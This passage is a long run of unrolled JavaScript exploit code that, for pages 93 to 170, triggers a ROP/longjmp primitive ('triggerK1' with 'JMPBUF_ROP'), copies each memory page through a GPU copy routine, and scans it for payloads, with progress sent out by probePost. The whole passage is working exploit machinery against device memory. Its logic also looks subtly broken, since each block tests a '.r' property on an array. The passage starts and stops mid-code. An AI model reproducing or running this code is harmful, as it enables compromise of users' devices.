      p12fdScans[93] = ss;
      if (ss.pays > 0) p12fdPayPages.push(93);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(94), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[94] = ss;
      if (ss.pays > 0) p12fdPayPages.push(94);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(95), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[95] = ss;
      if (ss.pays > 0) p12fdPayPages.push(95);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(96), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[96] = ss;
      if (ss.pays > 0) p12fdPayPages.push(96);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(97), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[97] = ss;
      if (ss.pays > 0) p12fdPayPages.push(97);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(98), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[98] = ss;
      if (ss.pays > 0) p12fdPayPages.push(98);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(99), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[99] = ss;
      if (ss.pays > 0) p12fdPayPages.push(99);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(100), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[100] = ss;
      if (ss.pays > 0) p12fdPayPages.push(100);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(101), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[101] = ss;
      if (ss.pays > 0) p12fdPayPages.push(101);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(102), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[102] = ss;
      if (ss.pays > 0) p12fdPayPages.push(102);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(103), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[103] = ss;
      if (ss.pays > 0) p12fdPayPages.push(103);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(104), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[104] = ss;
      if (ss.pays > 0) p12fdPayPages.push(104);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(105), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[105] = ss;
      if (ss.pays > 0) p12fdPayPages.push(105);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(106), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[106] = ss;
      if (ss.pays > 0) p12fdPayPages.push(106);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(107), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[107] = ss;
      if (ss.pays > 0) p12fdPayPages.push(107);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(108), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[108] = ss;
      if (ss.pays > 0) p12fdPayPages.push(108);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(109), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[109] = ss;
      if (ss.pays > 0) p12fdPayPages.push(109);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(110), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[110] = ss;
      if (ss.pays > 0) p12fdPayPages.push(110);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(111), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[111] = ss;
      if (ss.pays > 0) p12fdPayPages.push(111);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(112), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[112] = ss;
      if (ss.pays > 0) p12fdPayPages.push(112);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(113), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[113] = ss;
      if (ss.pays > 0) p12fdPayPages.push(113);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(114), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[114] = ss;
      if (ss.pays > 0) p12fdPayPages.push(114);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(115), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[115] = ss;
      if (ss.pays > 0) p12fdPayPages.push(115);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(116), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[116] = ss;
      if (ss.pays > 0) p12fdPayPages.push(116);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(117), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[117] = ss;
      if (ss.pays > 0) p12fdPayPages.push(117);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(118), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[118] = ss;
      if (ss.pays > 0) p12fdPayPages.push(118);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(119), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[119] = ss;
      if (ss.pays > 0) p12fdPayPages.push(119);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(120), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[120] = ss;
      if (ss.pays > 0) p12fdPayPages.push(120);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(121), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[121] = ss;
      if (ss.pays > 0) p12fdPayPages.push(121);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(122), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[122] = ss;
      if (ss.pays > 0) p12fdPayPages.push(122);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(123), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[123] = ss;
      if (ss.pays > 0) p12fdPayPages.push(123);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(124), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[124] = ss;
      if (ss.pays > 0) p12fdPayPages.push(124);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(125), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[125] = ss;
      if (ss.pays > 0) p12fdPayPages.push(125);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(126), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[126] = ss;
      if (ss.pays > 0) p12fdPayPages.push(126);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(127), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[127] = ss;
      if (ss.pays > 0) p12fdPayPages.push(127);
      probePost('p12fd-scan-progress', 'p=127|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(128), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[128] = ss;
      if (ss.pays > 0) p12fdPayPages.push(128);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(129), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[129] = ss;
      if (ss.pays > 0) p12fdPayPages.push(129);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(130), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[130] = ss;
      if (ss.pays > 0) p12fdPayPages.push(130);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(131), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[131] = ss;
      if (ss.pays > 0) p12fdPayPages.push(131);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(132), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[132] = ss;
      if (ss.pays > 0) p12fdPayPages.push(132);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(133), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[133] = ss;
      if (ss.pays > 0) p12fdPayPages.push(133);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(134), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[134] = ss;
      if (ss.pays > 0) p12fdPayPages.push(134);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(135), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[135] = ss;
      if (ss.pays > 0) p12fdPayPages.push(135);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(136), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[136] = ss;
      if (ss.pays > 0) p12fdPayPages.push(136);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(137), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[137] = ss;
      if (ss.pays > 0) p12fdPayPages.push(137);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(138), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[138] = ss;
      if (ss.pays > 0) p12fdPayPages.push(138);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(139), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[139] = ss;
      if (ss.pays > 0) p12fdPayPages.push(139);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(140), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[140] = ss;
      if (ss.pays > 0) p12fdPayPages.push(140);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(141), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[141] = ss;
      if (ss.pays > 0) p12fdPayPages.push(141);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(142), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[142] = ss;
      if (ss.pays > 0) p12fdPayPages.push(142);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(143), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[143] = ss;
      if (ss.pays > 0) p12fdPayPages.push(143);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(144), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[144] = ss;
      if (ss.pays > 0) p12fdPayPages.push(144);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(145), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[145] = ss;
      if (ss.pays > 0) p12fdPayPages.push(145);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(146), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[146] = ss;
      if (ss.pays > 0) p12fdPayPages.push(146);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(147), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[147] = ss;
      if (ss.pays > 0) p12fdPayPages.push(147);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(148), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[148] = ss;
      if (ss.pays > 0) p12fdPayPages.push(148);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(149), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[149] = ss;
      if (ss.pays > 0) p12fdPayPages.push(149);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(150), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[150] = ss;
      if (ss.pays > 0) p12fdPayPages.push(150);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(151), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[151] = ss;
      if (ss.pays > 0) p12fdPayPages.push(151);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(152), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[152] = ss;
      if (ss.pays > 0) p12fdPayPages.push(152);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(153), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[153] = ss;
      if (ss.pays > 0) p12fdPayPages.push(153);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(154), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[154] = ss;
      if (ss.pays > 0) p12fdPayPages.push(154);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(155), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[155] = ss;
      if (ss.pays > 0) p12fdPayPages.push(155);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(156), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[156] = ss;
      if (ss.pays > 0) p12fdPayPages.push(156);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(157), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[157] = ss;
      if (ss.pays > 0) p12fdPayPages.push(157);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(158), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[158] = ss;
      if (ss.pays > 0) p12fdPayPages.push(158);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(159), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[159] = ss;
      if (ss.pays > 0) p12fdPayPages.push(159);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(160), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[160] = ss;
      if (ss.pays > 0) p12fdPayPages.push(160);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(161), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[161] = ss;
      if (ss.pays > 0) p12fdPayPages.push(161);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(162), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[162] = ss;
      if (ss.pays > 0) p12fdPayPages.push(162);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(163), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[163] = ss;
      if (ss.pays > 0) p12fdPayPages.push(163);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(164), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[164] = ss;
      if (ss.pays > 0) p12fdPayPages.push(164);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(165), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[165] = ss;
      if (ss.pays > 0) p12fdPayPages.push(165);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(166), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[166] = ss;
      if (ss.pays > 0) p12fdPayPages.push(166);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(167), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[167] = ss;
      if (ss.pays > 0) p12fdPayPages.push(167);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(168), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[168] = ss;
      if (ss.pays > 0) p12fdPayPages.push(168);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(169), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[169] = ss;
      if (ss.pays > 0) p12fdPayPages.push(169);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(170), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
